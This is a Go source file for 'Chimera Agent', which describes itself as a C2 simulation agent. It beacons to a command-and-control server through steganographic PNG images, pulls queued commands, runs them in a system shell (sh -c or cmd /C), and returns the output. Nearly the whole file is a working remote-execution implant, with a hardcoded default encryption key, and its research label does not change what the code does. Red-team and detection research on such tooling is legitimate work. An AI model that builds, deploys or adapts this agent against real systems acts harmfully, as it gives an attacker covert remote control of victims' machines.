// Chimera Agent — Lightweight Go-based C2 simulation agent.
//
// The agent runs a beacon loop that periodically checks in with the
// C2 server using steganographic PNG images. It polls for pending
// commands, executes them, and sends results back.
//
// Usage:
//
//	go run . -server http://127.0.0.1:8443 -interval 5s
package main

import (
	"context"
	"encoding/hex"
	"flag"
	"fmt"
	"log"
	"os"
	"os/exec"
	"os/signal"
	"runtime"
	"strings"
	"sync"
	"syscall"
	"time"

	"chimera-agent/client"
)

func main() {
	serverURL := flag.String("server", "http://127.0.0.1:8443", "C2 server URL")
	interval := flag.Duration("interval", 5*time.Second, "Beacon interval")
	keyHex := flag.String("key", "", "AES-256 key in hex (64 chars). If empty, uses a default dev key.")
	flag.Parse()

	// Resolve key
	var key []byte
	if *keyHex != "" {
		var err error
		key, err = hex.DecodeString(*keyHex)
		if err != nil || len(key) != 32 {
			log.Fatal("Invalid key: must be 64 hex characters (32 bytes)")
		}
	} else {
		// Default development key (NOT secure — for research/demo only)
		key = []byte("ChimeraDefaultKey!32bytesLong!!")
		if len(key) != 32 {
			log.Fatal("Default key length mismatch")
		}
	}

	hostname, _ := os.Hostname()
	agentID := fmt.Sprintf("agent-%s-%d", hostname, os.Getpid())

	c := client.New(client.Config{
		ServerURL:   *serverURL,
		AgentID:     agentID,
		Key:         key,
		BeaconSleep: *interval,
	})

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	// Handle graceful shutdown
	sigCh := make(chan os.Signal, 1)
	signal.Notify(sigCh, syscall.SIGINT, syscall.SIGTERM)
	go func() {
		<-sigCh
		log.Println("[*] Shutting down…")
		cancel()
	}()

	log.Printf("[*] Chimera Agent starting")
	log.Printf("[*] ID       : %s", agentID)
	log.Printf("[*] Server   : %s", *serverURL)
	log.Printf("[*] Interval : %s", *interval)
	log.Printf("[*] OS       : %s/%s", runtime.GOOS, runtime.GOARCH)

	var wg sync.WaitGroup

	// Beacon goroutine
	wg.Add(1)
	go func() {
		defer wg.Done()
		beaconLoop(ctx, c, hostname, *interval)
	}()

	// Task polling goroutine
	wg.Add(1)
	go func() {
		defer wg.Done()
		taskLoop(ctx, c, *interval)
	}()

	wg.Wait()
	log.Println("[*] Agent stopped.")
}

func beaconLoop(ctx context.Context, c *client.Client, hostname string, interval time.Duration) {
	osInfo := fmt.Sprintf("%s/%s", runtime.GOOS, runtime.GOARCH)
	ticker := time.NewTicker(interval)
	defer ticker.Stop()

	// Initial beacon
	if err := c.Beacon(hostname, osInfo); err != nil {
		log.Printf("[!] Beacon error: %v", err)
	} else {
		log.Println("[+] Beacon sent")
	}

	for {
		select {
		case <-ctx.Done():
			return
		case <-ticker.C:
			if err := c.Beacon(hostname, osInfo); err != nil {
				log.Printf("[!] Beacon error: %v", err)
			} else {
				log.Println("[+] Beacon sent")
			}
		}
	}
}

func taskLoop(ctx context.Context, c *client.Client, interval time.Duration) {
	ticker := time.NewTicker(interval)
	defer ticker.Stop()

	for {
		select {
		case <-ctx.Done():
			return
		case <-ticker.C:
			task, err := c.FetchTask()
			if err != nil {
				log.Printf("[!] Task fetch error: %v", err)
				continue
			}
			if task == nil {
				continue // no pending task
			}

			log.Printf("[+] Received task #%d: %s", task.CmdID, task.Command)

			// Execute the command
			output := executeCommand(ctx, task.Command)

			// Send result back
			if err := c.SendResult(task.CmdID, output); err != nil {
				log.Printf("[!] Result send error: %v", err)
			} else {
				log.Printf("[+] Result sent for task #%d", task.CmdID)
			}
		}
	}
}

func executeCommand(ctx context.Context, command string) string {
	parts := strings.Fields(command)
	if len(parts) == 0 {
		return "(empty command)"
	}

	var cmd *exec.Cmd
	if runtime.GOOS == "windows" {
		cmd = exec.CommandContext(ctx, "cmd", "/C", command)
	} else {
		cmd = exec.CommandContext(ctx, "sh", "-c", command)
	}

	out, err := cmd.CombinedOutput()
	if err != nil {
		return fmt.Sprintf("%s\nError: %v", string(out), err)
	}
	return string(out)
}
